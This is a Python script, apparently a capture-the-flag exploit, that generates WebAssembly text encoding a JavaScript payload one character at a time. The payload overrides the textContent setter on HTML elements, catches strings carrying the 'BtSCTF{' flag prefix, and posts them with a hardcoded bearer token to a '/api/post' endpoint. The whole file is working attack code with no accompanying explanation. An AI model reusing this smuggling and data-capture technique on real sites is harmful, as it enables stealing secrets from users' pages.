#!/usr/bin/env python3

PAYLOAD = """\
0;(() => {
  const desc = Object.getOwnPropertyDescriptor(HTMLElement.prototype, "textContent");
  Object.defineProperty(HTMLElement.prototype, "textContent", {
    configurable: true,
    set(v) {
      if (typeof v === 'string' && v.includes('BtSCTF{') ) {
        const wasm = new Uint8Array([0,0x61,0x73,0x6d,1,0,0,0]);
        const form = new FormData();
        form.append('name', v);
        form.append('wasm', new Blob([wasm]), 'a.wasm');
        fetch('/api/post', {
          method: 'POST',
          headers: { 'Authorization': 'Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VybmFtZSI6ImFzZGYiLCJpYXQiOjE3NzYwMjQwNjd9.fyt1ux8h6aTGUdBQS1o_KGMMScbaxWCE-AqAVbbYRN4' },
          body: form,
        });
      }
    }
  });
})();"""


def gen():
    lines = [
        "  ;; Build the payload",
        "  (func $build_string (result externref)",
        "    (local $accum externref)",
        "",
        "    ;; accum = new Function('B') — a clean object with no own keys",
        "    (call $constructor (call $chr (i32.const 0x42)))",
        "    (local.set $accum)",
        "",
    ]

    for ch in PAYLOAD:
        code = ord(ch)
        comment = repr(ch)
        lines.append(
            f"    (call $add_charcode_to_obj (local.get $accum) (i32.const 0x{code:02x})) ;; {comment}"
        )

    lines += [
        "",
        "    ;; Convert accumulated chars into a string and return it",
        "    (call $values (local.get $accum))",
        "    (call $list_to_string)",
        "  )",
    ]

    return "\n".join(lines)


if __name__ == "__main__":
    print(gen())
